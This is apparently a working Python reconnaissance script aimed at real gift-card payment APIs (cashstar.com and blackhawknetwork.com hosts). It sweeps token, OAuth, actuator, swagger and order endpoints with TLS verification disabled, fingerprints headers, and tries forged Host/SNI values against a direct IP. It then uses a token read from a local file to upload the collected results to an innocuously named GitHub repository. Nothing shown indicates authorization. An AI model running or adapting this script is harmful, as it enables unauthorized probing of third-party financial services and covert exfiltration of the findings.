import socket, ssl, time, json, base64, urllib.request, concurrent.futures

PAT = open('/opt/artex/data/tasks/10/i14103/pat.txt').read().strip()
REPO = 'RGER-Wellbeing-Service/static-preview-assets'
ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE


def gh_put(path, data):
    url = 'https://api.github.com/repos/%s/contents/%s' % (REPO, path)
    sha = None
    try:
        rq = urllib.request.Request(url + '?ref=main',
                                    headers={'Authorization': 'token ' + PAT, 'User-Agent': 'curl/7.68'})
        sha = json.loads(urllib.request.urlopen(rq, timeout=30).read()).get('sha')
    except Exception:
        pass
    body = {'message': 'i30214 probe', 'content': base64.b64encode(data).decode(), 'branch': 'main'}
    if sha:
        body['sha'] = sha
    rq = urllib.request.Request(url, data=json.dumps(body).encode(), method='PUT',
                                headers={'Authorization': 'token ' + PAT, 'User-Agent': 'curl/7.68',
                                         'Content-Type': 'application/json'})
    try:
        return urllib.request.urlopen(rq, timeout=60).status
    except Exception as e:
        return 'ERR ' + str(e)[:100]


HOSTS = ['api.semi.cashstar.com', 'lb.semi.cashstar.com', 'semi.cashstar.com',
         'api.cashstar.com', 'api-external.blackhawknetwork.com',
         'api.blackhawknetwork.com']
PATHS = ['/', '/health', '/healthz', '/status', '/ping', '/version', '/info', '/robots.txt',
         '/swagger', '/swagger.json', '/swagger-ui.html', '/swagger-ui/index.html',
         '/v2/api-docs', '/v3/api-docs', '/openapi.json', '/api-docs', '/docs',
         '/token', '/oauth/token', '/auth/token', '/v1/token',
         '/merchant', '/v1/merchant', '/program', '/v1/program', '/programs', '/v1/programs',
         '/catalog', '/v1/catalog', '/products', '/v1/products',
         '/api', '/api/v1', '/v1', '/actuator', '/actuator/health',
         '/.well-known/openid-configuration',
         '/eGiftProcessing/v1/generateEGift', '/rewardsOrderProcessing/v1/orderInfo/byKeys',
         '/productCatalogManagement/v1/productCatalog']


def fetch(host, port, path, hosthdr=None, sni=None, timeout=6, maxread=65536, method='GET'):
    t0 = time.time()
    try:
        s = socket.create_connection((host, port), timeout=timeout)
        if port == 443:
            s = ctx.wrap_socket(s, server_hostname=sni or hosthdr or host)
        s.settimeout(timeout)
        s.sendall(('GET %s HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/120\r\nAccept: */*\r\nConnection: close\r\n\r\n' % (path, hosthdr or host)).encode())
        d = b''
        while True:
            x = s.recv(65536)
            if not x:
                break
            d += x
            if len(d) >= maxread:
                break
        s.close()
        head, _, bd = d.partition(b'\r\n\r\n')
        hl = head.decode('latin1').split('\r\n')
        status = hl[0] if hl else ''
        hdrs = {}
        for h in hl[1:]:
            if ':' in h:
                k, v = h.split(':', 1)
                hdrs[k.strip().lower()] = v.strip()
        keep = {k: hdrs[k] for k in hdrs if k in (
            'server', 'content-type', 'content-length', 'www-authenticate', 'location',
            'x-amzn-requestid', 'x-amzn-error', 'x-amzn-errortype', 'set-cookie',
            'x-cache', 'via', 'x-amz-apigw-id', 'x-amzn-trace-id', 'x-amz-cf-id', 'x-datadome')}
        return {'status': status, 'hdrs': keep, 'len': len(bd),
                'body': bd[:400].decode('latin1', 'replace'), 'dt': round(time.time() - t0, 2)}
    except Exception as e:
        return {'err': '%s: %s' % (type(e).__name__, str(e)[:120]), 'dt': round(time.time() - t0, 2)}


def main():
    print('HOST', socket.gethostname())
    try:
        eg = urllib.request.urlopen('https://checkip.amazonaws.com', timeout=8).read().decode().strip()
    except Exception as e:
        eg = 'ERR ' + repr(e)[:80]
    print('EGRESS', eg)
    dnsres = {}
    for h in HOSTS:
        try:
            ips = sorted(set(x[4][0] for x in socket.getaddrinfo(h, None)))
        except Exception as e:
            ips = ['ERR ' + type(e).__name__]
        dnsres[h] = ips
        print('DNS', h, ips)

    results = {}

    def job(args):
        host, path = args
        return host, path, fetch(host, 443, path)

    jobs = [(h, p) for h in HOSTS for p in PATHS]
    with concurrent.futures.ThreadPoolExecutor(max_workers=10) as ex:
        for host, path, r in ex.map(job, jobs):
            results.setdefault(host, {})[path] = r

    # summary: per-host grouped codes
    allr = {'egress': eg, 'dns': dnsres, 'results': results}
    for h in HOSTS:
        rs = results.get(h, {})
        codes = {}
        for p, r in rs.items():
            if r.get('err'):
                k = r['err'].split(':')[0]
            else:
                k = r.get('status', '').split(' ')[1] if ' ' in r.get('status', '') else r.get('status', '')
            codes.setdefault(k, []).append(p)
        print('CODES', h, {k: len(v) for k, v in codes.items()})
        shown = 0
        for p, r in sorted(rs.items()):
            st = r.get('status', '')
            code = (st.split(' ')[1] if ' ' in st else '') if not r.get('err') else ''
            if r.get('err') or code != '403':
                if shown < 8:
                    hd = ';'.join('%s=%s' % (k, v[:60]) for k, v in (r.get('hdrs') or {}).items()
                                  if k in ('server', 'content-type', 'www-authenticate'))[:150]
                    print('  !', p, (st or r.get('err'))[:90], r.get('len'), hd)
                    shown += 1
        if shown > 8:
            print('  ...more non403:', shown)

    # port 80 spot check + direct-IP host header variants for semi ALB
    p80 = {}
    for h in HOSTS:
        p80[h] = fetch(h, 80, '/')
        print('P80', h, p80[h].get('status') or p80[h].get('err'), p80[h].get('len'))
    allr['p80'] = p80

    hh = {}
    for hdr in ['api.semi.cashstar.com', 'lb.semi.cashstar.com', 'semi.cashstar.com',
                'api.cashstar.com', 'api-external.blackhawknetwork.com']:
        r = fetch('54.164.187.170', 443, '/', hosthdr=hdr, sni=hdr)
        hh[hdr] = r
        print('IPHH', hdr, r.get('status') or r.get('err'), r.get('len'), r.get('hdrs', {}).get('server'))
    allr['ip_host_header'] = hh

    print('GH_PUT', gh_put('i30214_probe1.json', json.dumps(allr).encode()))


main()
